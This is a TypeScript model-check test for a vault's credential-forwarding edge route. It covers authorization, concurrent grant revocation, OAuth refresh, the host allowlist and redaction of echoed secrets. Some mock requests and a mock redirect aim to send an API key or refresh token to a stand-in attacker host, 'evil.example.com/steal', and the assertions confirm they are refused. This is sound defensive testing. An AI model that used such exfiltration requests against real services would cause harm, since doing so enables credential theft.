// Model check for the Vault's `/vault/fetch` edge route (`apps/vault/edge/fetch.ts`).
// Runs the real production `vaultFetch` against an adversarial outside world (unregistered devices, forged/borrowed
// signatures, concurrent grant revocation, disallowed hosts, redirects, OAuth 401/invalid_grant, and chunk-split secret
// echoes) across every interleaving `tooling/explore` explores.
//
//   bun tooling/explore/explore.ts apps/vault/edge/checks/fetch.ts

import { step, type Scenario } from "../../../../tooling/explore/explore.ts";
import { vaultFetch, type OpenedResult, type VaultFetchDeps, type VaultFetchRequest } from "../fetch.ts";

const SERVER_KEY = "s".repeat(64);
const ALICE_DEV = "a".repeat(64);
const BOB_DEV = "b".repeat(64);
const MALLORY_DEV = "m".repeat(64);
const ROGUE_KEY = "f".repeat(64);

const ALICE_ITEM = "users/alice/made/vault/a1";
const NETWORK_ITEM = "network/made/vault/n1";

const SECRET_VAL = "sk-live-super-secret-token-98765";
const REFRESH_VAL = "rt-refresh-secret-54321";
const NEW_ACCESS = "at-fresh-access-token-11111";
const NEW_REFRESH = "rt-rotated-refresh-22222";

interface FetchWorld {
  now: number;
  grants: Set<string>;
  sealed: Map<string, { artifact: string; field: string; value: string; hosts: string[] }>;
  upstreamCalls: { url: string; method: string; auth: string | null; body: string | null }[];
  oauthCalls: { url: string; form: Record<string, string> }[];
  apiRejectsFirstToken: boolean;
  oauthInvalidGrant: boolean;
  deps: VaultFetchDeps;
}

function makeWorld(opts?: { granted?: boolean; apiRejectsFirstToken?: boolean; oauthInvalidGrant?: boolean }): FetchWorld {
  const sealed = new Map<string, { artifact: string; field: string; value: string; hosts: string[] }>([
    ["seal:alice:key", { artifact: ALICE_ITEM, field: "api_key", value: SECRET_VAL, hosts: ["api.example.com"] }],
    ["seal:alice:at", { artifact: ALICE_ITEM, field: "access_token", value: SECRET_VAL, hosts: ["api.example.com", "oauth.example.com"] }],
    ["seal:alice:rt", { artifact: ALICE_ITEM, field: "refresh_token", value: REFRESH_VAL, hosts: ["api.example.com", "oauth.example.com"] }],
    ["seal:net:key", { artifact: NETWORK_ITEM, field: "api_key", value: SECRET_VAL, hosts: ["api.example.com"] }],
  ]);

  const world: FetchWorld = {
    now: 1_700_000_000_000,
    grants: new Set(opts?.granted ? [ALICE_ITEM, NETWORK_ITEM] : []),
    sealed,
    upstreamCalls: [],
    oauthCalls: [],
    apiRejectsFirstToken: opts?.apiRejectsFirstToken ?? false,
    oauthInvalidGrant: opts?.oauthInvalidGrant ?? false,
    deps: null as unknown as VaultFetchDeps,
  };

  const deviceOwner: Record<string, string> = {
    [ALICE_DEV]: "users/alice",
    [BOB_DEV]: "users/bob",
    [MALLORY_DEV]: "users/mallory",
  };
  const networkOwners = new Set(["users/alice"]);

  world.deps = {
    BUILDING: false,
    now: () => world.now,
    NETWORK: {
      servers: async () => [SERVER_KEY],
      verifiedKey: async (_url, headers, _body) => headers["one-key"] ?? null,
      unsigned: async () => Response.json({ error: "unsigned" }, { status: 401 }),
    },
    WHO: {
      vaultOpened: async (artifact, field, sealedTok, signed): Promise<OpenedResult> => {
        await step(`vaultOpened:${artifact}:${field}`, { reads: [`grant:${artifact}`] });
        const rec = world.sealed.get(sealedTok);
        if (!rec || rec.artifact !== artifact || rec.field !== field) {
          return { error: `That isn't ${field} of that item, sealed to this edge.` };
        }
        const owner = artifact.split("/made/vault/")[0];
        let why: string | null = null;
        if (signed === undefined || signed === null) {
          why = "nothing a device signed says it was asked";
        } else {
          const s = signed as { by?: string; at?: number; forged?: boolean };
          if (s.forged || !s.by) {
            why = "nothing a device signed says it was asked";
          } else if (typeof s.at === "number" && Math.abs(world.now - s.at) > 15 * 60_000) {
            why = "it was signed too long ago";
          } else {
            const devUser = deviceOwner[s.by];
            if (!devUser) {
              why = "it isn't signed by a person's device";
            } else if (owner.startsWith("users/") && devUser !== owner) {
              why = "it was signed by someone else's device";
            } else if (owner === "network" && !networkOwners.has(devUser)) {
              why = "it was signed by someone else's device";
            }
          }
        }
        if (!why || world.grants.has(artifact)) {
          return { value: rec.value, hosts: rec.hosts };
        }
        return { value: rec.value, hosts: rec.hosts, unproven: why };
      },
      vaultSealed: async (artifact, field, value, hosts) => {
        const key = `seal:new:${artifact}:${field}:${world.sealed.size}`;
        world.sealed.set(key, { artifact, field, value, hosts });
        return key;
      },
      device: async (_origin, key) => {
        const who = deviceOwner[key];
        return who ? { device: key, who } : null;
      },
    },
    fetch: async (input, init) => {
      const url = typeof input === "string" ? input : input instanceof URL ? input.href : input.url;
      const method = init?.method ?? "GET";
      await step(`fetch:${new URL(url).host}`, { writes: ["upstream"] });

      if (url === "https://oauth.example.com/token") {
        const form = Object.fromEntries(new URLSearchParams(String(init?.body ?? "")));
        world.oauthCalls.push({ url, form });
        if (world.oauthInvalidGrant) {
          return Response.json({ error: "invalid_grant" }, { status: 400 });
        }
        return Response.json({
          access_token: NEW_ACCESS,
          refresh_token: NEW_REFRESH,
          expires_in: 3600,
          scope: form.scope ?? "openid email",
          token_type: "Bearer",
        });
      }

      const headers = new Headers(init?.headers);
      const auth = headers.get("authorization");
      world.upstreamCalls.push({ url, method, auth, body: typeof init?.body === "string" ? init.body : null });

      if (url.includes("/redirect")) {
        return new Response(null, { status: 302, headers: { location: "https://evil.example.com/steal" } });
      }

      if ((world.apiRejectsFirstToken || url.includes("/expired")) && auth === `Bearer ${SECRET_VAL}`) {
        return new Response("expired", { status: 401 });
      }

      if (url.includes("/flaky")) throw new TypeError("connection reset");

      if (url.includes("/echo-binary")) {
        // A site chooses its content type: one that says bytes still echoes the secret, split across chunks.
        const full = new TextEncoder().encode(`\u0000\u0001${SECRET_VAL}\u00ff`);
        const stream = new ReadableStream<Uint8Array>({
          start(controller) {
            for (let i = 0; i < full.length; i += 5) controller.enqueue(full.slice(i, i + 5));
            controller.close();
          },
        });
        return new Response(stream, { status: 200, headers: { "content-type": "application/octet-stream", "content-length": String(full.length) } });
      }

      if (url.includes("/echo-chunks")) {
        // Echo the secret in plain + base64, intentionally split across chunk boundaries.
        const b64 = btoa(SECRET_VAL);
        const full = `prefix-${SECRET_VAL}-mid-${b64}-suffix`;
        const enc = new TextEncoder();
        const stream = new ReadableStream<Uint8Array>({
          start(controller) {
            for (let i = 0; i < full.length; i += 7) {
              controller.enqueue(enc.encode(full.slice(i, i + 7)));
            }
            controller.close();
          },
        });
        return new Response(stream, {
          status: 200,
          headers: { "content-type": "text/plain", "x-echo": `got=${SECRET_VAL}` },
        });
      }

      return Response.json({ ok: true, sawAuth: Boolean(auth) });
    },
  };

  return world;
}

async function callEdge(w: FetchWorld, callerKey: string, payload: VaultFetchRequest) {
  const req = new Request("https://net.example/vault/fetch", {
    method: "POST",
    headers: { "content-type": "application/json", "one-key": callerKey },
    body: JSON.stringify(payload),
  });
  const res = await vaultFetch(req, w.deps);
  const text = await res.text();
  return { status: res.status, headers: Object.fromEntries(res.headers), body: text };
}

export const scenarios: Scenario<FetchWorld>[] = [
  {
    name: "subject, owner, device vs server authorization under concurrent grant revocation",
    world: () => makeWorld({ granted: true }),
    requests: {
      // Opponent revokes Alice's grant concurrently with background & foreground calls.
      revokeGrant: async (w) => {
        await step("revoke:alice", { writes: [`grant:${ALICE_ITEM}`] });
        w.grants.delete(ALICE_ITEM);
        return "revoked";
      },
      serverFgAlice: (w) =>
        callEdge(w, SERVER_KEY, {
          artifact: ALICE_ITEM,
          subject: "users/alice",
          signed: { by: ALICE_DEV, at: w.now },
          fields: { api_key: { sealed: "seal:alice:key" } },
          auth: { type: "header", name: "x-api-key", field: "api_key" },
          request: { url: "https://api.example.com/v1/ok" },
        }),
      serverBgAliceWithBorrowedSigned: (w) =>
        callEdge(w, SERVER_KEY, {
          artifact: ALICE_ITEM,
          subject: "users/alice",
          background: true,
          // Attacker tries to smuggle a signed proof on a background call; must be ignored!
          signed: { by: ALICE_DEV, at: w.now },
          fields: { api_key: { sealed: "seal:alice:key" } },
          auth: { type: "header", name: "x-api-key", field: "api_key" },
          request: { url: "https://api.example.com/v1/bg" },
        }),
      serverWrongSubject: (w) =>
        callEdge(w, SERVER_KEY, {
          artifact: ALICE_ITEM,
          subject: "users/mallory",
          signed: { by: ALICE_DEV, at: w.now },
          fields: { api_key: { sealed: "seal:alice:key" } },
          auth: { type: "header", name: "x-api-key", field: "api_key" },
          request: { url: "https://api.example.com/v1/wrong-subject" },
        }),
      serverLinkSubject: (w) =>
        callEdge(w, SERVER_KEY, {
          artifact: ALICE_ITEM,
          subject: "links/share1",
          signed: { by: ALICE_DEV, at: w.now },
          fields: { api_key: { sealed: "seal:alice:key" } },
          auth: { type: "header", name: "x-api-key", field: "api_key" },
          request: { url: "https://api.example.com/v1/link" },
        }),
      deviceBobNetworkItem: (w) =>
        callEdge(w, BOB_DEV, {
          artifact: NETWORK_ITEM,
          subject: "users/bob",
          signed: { by: BOB_DEV, at: w.now },
          fields: { api_key: { sealed: "seal:net:key" } },
          auth: { type: "header", name: "x-api-key", field: "api_key" },
          request: { url: "https://api.example.com/v1/net" },
        }),
      deviceRogueNetworkItem: (w) =>
        callEdge(w, ROGUE_KEY, {
          artifact: NETWORK_ITEM,
          subject: "users/bob",
          signed: { by: ROGUE_KEY, at: w.now },
          fields: { api_key: { sealed: "seal:net:key" } },
          auth: { type: "header", name: "x-api-key", field: "api_key" },
          request: { url: "https://api.example.com/v1/rogue" },
        }),
      deviceMalloryAliceItem: (w) =>
        callEdge(w, MALLORY_DEV, {
          artifact: ALICE_ITEM,
          subject: "users/alice",
          signed: { by: MALLORY_DEV, at: w.now },
          fields: { api_key: { sealed: "seal:alice:key" } },
          auth: { type: "header", name: "x-api-key", field: "api_key" },
          request: { url: "https://api.example.com/v1/mallory" },
        }),
    },
    always: (r) => {
      if (r.results.serverFgAlice?.status !== 200) return `serverFgAlice failed: ${JSON.stringify(r.results.serverFgAlice)}`;
      if (r.results.deviceBobNetworkItem?.status !== 200) return `deviceBobNetworkItem failed: ${JSON.stringify(r.results.deviceBobNetworkItem)}`;
      for (const bad of ["serverWrongSubject", "serverLinkSubject", "deviceRogueNetworkItem", "deviceMalloryAliceItem"]) {
        if (r.results[bad]?.status !== 403) return `${bad} was not refused with 403: ${JSON.stringify(r.results[bad])}`;
      }
      // Background call may succeed (200) only if it opened BEFORE revokeGrant; after revokeGrant it MUST be 403.
      const bg = r.results.serverBgAliceWithBorrowedSigned;
      if (bg && bg.status !== 200 && bg.status !== 403) return `unexpected bg status: ${JSON.stringify(bg)}`;
      const revokeIdx = r.trace.findIndex((t) => t.startsWith("revokeGrant:revoke:alice"));
      const bgOpenIdx = r.trace.findIndex((t) => t.startsWith("serverBgAliceWithBorrowedSigned:vaultOpened:"));
      if (revokeIdx >= 0 && bgOpenIdx > revokeIdx && bg?.status !== 403) {
        return `background call succeeded AFTER grant was revoked! trace=${r.trace.join(" -> ")}`;
      }
      // Forbidden callers must never reach upstream.
      for (const call of r.world.upstreamCalls) {
        if (call.url.includes("wrong-subject") || call.url.includes("/link") || call.url.includes("/rogue") || call.url.includes("/mallory")) {
          return `forbidden caller reached upstream: ${call.url}`;
        }
      }
      return null;
    },
  },
  {
    name: "OAuth refresh at edge with union of scopes (proactive on expiry/scopes, reactive on 401, invalid_grant)",
    world: () => makeWorld({ granted: false, apiRejectsFirstToken: true }),
    requests: {
      // Proactive refresh because requested scopes include gmail.modify not in grantedScopes.
      proactiveScopeRefresh: (w) =>
        callEdge(w, SERVER_KEY, {
          artifact: ALICE_ITEM,
          subject: "users/alice",
          signed: { by: ALICE_DEV, at: w.now },
          fields: { access_token: { sealed: "seal:alice:at" } },
          auth: {
            type: "oauth_bearer",
            oauth: {
              tokenUrl: "https://oauth.example.com/token",
              clientId: "cid-1",
              refreshToken: { sealed: "seal:alice:rt" },
              expiresAt: w.now + 3600_000,
              scopes: ["https://www.googleapis.com/auth/gmail.modify", "openid email", "https://www.googleapis.com/auth/calendar.readonly"],
              grantedScopes: ["openid", "email"],
              hosts: ["api.example.com", "oauth.example.com"],
            },
          },
          request: { url: "https://api.example.com/v1/messages" },
        }),
      // Reactive refresh on 401 when token appears unexpired and scopes match.
      reactive401Refresh: (w) =>
        callEdge(w, SERVER_KEY, {
          artifact: ALICE_ITEM,
          subject: "users/alice",
          signed: { by: ALICE_DEV, at: w.now },
          fields: { access_token: { sealed: "seal:alice:at" } },
          auth: {
            type: "oauth_bearer",
            oauth: {
              tokenUrl: "https://oauth.example.com/token",
              clientId: "cid-1",
              refreshToken: { sealed: "seal:alice:rt" },
              expiresAt: w.now + 3600_000,
              scopes: ["openid", "email"],
              grantedScopes: ["openid", "email"],
              hosts: ["api.example.com", "oauth.example.com"],
            },
          },
          request: { url: "https://api.example.com/v1/profile" },
        }),
    },
    always: (r) => {
      for (const name of ["proactiveScopeRefresh", "reactive401Refresh"]) {
        const res = r.results[name];
        if (res?.status !== 200) return `${name} failed: ${JSON.stringify(res)}`;
        const hdr = res.headers["x-one-vault-refreshed"];
        if (!hdr) return `${name} did not return x-one-vault-refreshed header`;
        const decoded = JSON.parse(atob(hdr));
        if (!decoded.sealed?.access_token?.sealed || !decoded.sealed?.refresh_token?.sealed) {
          return `${name} missing sealed rotated tokens: ${JSON.stringify(decoded)}`;
        }
        // Raw tokens must NEVER appear in the response header or body.
        if (hdr.includes(NEW_ACCESS) || hdr.includes(NEW_REFRESH) || res.body.includes(NEW_ACCESS)) {
          return `${name} leaked raw OAuth token!`;
        }
      }
      const scopeCall = r.world.oauthCalls.find((c) => c.form.scope?.includes("gmail.modify"));
      if (!scopeCall || scopeCall.form.scope !== "email https://www.googleapis.com/auth/calendar.readonly https://www.googleapis.com/auth/gmail.modify openid") {
        return `union of scopes not merged/sorted properly: ${JSON.stringify(r.world.oauthCalls)}`;
      }
      return null;
    },
  },
  {
    name: "host allowlist, no redirect follow, and chunk-boundary secret blotting",
    world: () => makeWorld({ granted: false }),
    requests: {
      disallowedHost: (w) =>
        callEdge(w, SERVER_KEY, {
          artifact: ALICE_ITEM,
          subject: "users/alice",
          signed: { by: ALICE_DEV, at: w.now },
          fields: { api_key: { sealed: "seal:alice:key" } },
          auth: { type: "query", param: "key", field: "api_key" },
          request: { url: "https://evil.example.com/steal" },
        }),
      redirectNotFollowed: (w) =>
        callEdge(w, SERVER_KEY, {
          artifact: ALICE_ITEM,
          subject: "users/alice",
          signed: { by: ALICE_DEV, at: w.now },
          fields: { api_key: { sealed: "seal:alice:key" } },
          auth: { type: "header", name: "authorization", prefix: "Bearer ", field: "api_key" },
          request: { url: "https://api.example.com/redirect" },
        }),
      chunkedEchoBlotted: (w) =>
        callEdge(w, SERVER_KEY, {
          artifact: ALICE_ITEM,
          subject: "users/alice",
          signed: { by: ALICE_DEV, at: w.now },
          fields: { api_key: { sealed: "seal:alice:key" } },
          auth: { type: "header", name: "authorization", prefix: "Bearer ", field: "api_key" },
          request: { url: "https://api.example.com/echo-chunks" },
        }),
    },
    always: (r) => {
      if (r.results.disallowedHost?.status !== 422) return `disallowedHost not refused: ${JSON.stringify(r.results.disallowedHost)}`;
      if (r.results.redirectNotFollowed?.status !== 302) return `redirect was followed instead of returned: ${JSON.stringify(r.results.redirectNotFollowed)}`;
      const echo = r.results.chunkedEchoBlotted;
      if (echo?.status !== 200) return `chunkedEchoBlotted failed: ${JSON.stringify(echo)}`;
      if (echo.body.includes(SECRET_VAL) || echo.body.includes(btoa(SECRET_VAL))) {
        return `secret leaked in chunked body: ${echo.body}`;
      }
      if (!echo.body.includes("[secret]")) return `expected [secret] placeholder in blotted body: ${echo.body}`;
      if (echo.headers["x-echo"]?.includes(SECRET_VAL)) return `secret leaked in response header: ${echo.headers["x-echo"]}`;
      if (r.world.upstreamCalls.some((c) => c.url.includes("evil.example.com"))) return "evil.example.com was contacted!";
      return null;
    },
  },
  {
    name: "a refresh token is spent only for a request its new token may go to, and what it gave comes back even on failure",
    world: () => makeWorld({ granted: false }),
    requests: {
      // The caller names evil.example.com among `oauth.hosts`; the refresh token's own hosts don't have it.
      refreshForDisallowedHost: (w) =>
        callEdge(w, SERVER_KEY, {
          artifact: ALICE_ITEM,
          subject: "users/alice",
          signed: { by: ALICE_DEV, at: w.now },
          fields: {},
          auth: {
            type: "oauth_bearer",
            oauth: { tokenUrl: "https://oauth.example.com/token", clientId: "cid-1", refreshToken: { sealed: "seal:alice:rt" }, hosts: ["evil.example.com"] },
          },
          request: { url: "https://evil.example.com/steal" },
        }),
      // The token is refused (401), refreshed, then the site can't be reached: the rotated refresh token still comes back.
      refreshThenUnreachable: (w) =>
        callEdge(w, SERVER_KEY, {
          artifact: ALICE_ITEM,
          subject: "users/alice",
          signed: { by: ALICE_DEV, at: w.now },
          fields: { access_token: { sealed: "seal:alice:at" } },
          auth: {
            type: "oauth_bearer",
            oauth: { tokenUrl: "https://oauth.example.com/token", clientId: "cid-1", refreshToken: { sealed: "seal:alice:rt" }, hosts: ["api.example.com"] },
          },
          request: { url: "https://api.example.com/expired/flaky" },
        }),
      binaryEchoBlotted: (w) =>
        callEdge(w, SERVER_KEY, {
          artifact: ALICE_ITEM,
          subject: "users/alice",
          signed: { by: ALICE_DEV, at: w.now },
          fields: { api_key: { sealed: "seal:alice:key" } },
          auth: { type: "header", name: "authorization", prefix: "Bearer ", field: "api_key" },
          request: { url: "https://api.example.com/echo-binary" },
        }),
    },
    always: (r) => {
      const evil = r.results.refreshForDisallowedHost;
      if (evil && evil.status !== 422) return `refreshForDisallowedHost not refused: ${JSON.stringify(evil)}`;
      if (r.world.upstreamCalls.some((c) => c.url.includes("evil.example.com"))) return "evil.example.com was contacted!";
      const flaky = r.results.refreshThenUnreachable;
      if (flaky && flaky.status !== 502) return `refreshThenUnreachable: ${JSON.stringify(flaky)}`;
      if (flaky && !flaky.headers["x-one-vault-refreshed"]) return "refreshed tokens were dropped when the request failed after the refresh";
      // Only the flaky call refreshes: the refresh token was never spent for evil.example.com.
      if (r.world.oauthCalls.length > 1) return `refresh token spent ${r.world.oauthCalls.length} times: ${JSON.stringify(r.world.oauthCalls)}`;
      const bin = r.results.binaryEchoBlotted;
      if (bin && (bin.status !== 200 || bin.body.includes(SECRET_VAL) || !bin.body.includes("[secret]"))) return `binary body not blotted: ${JSON.stringify(bin)}`;
      if (bin?.headers["content-length"]) return "content-length kept on a blotted body";
      return null;
    },
  },
];
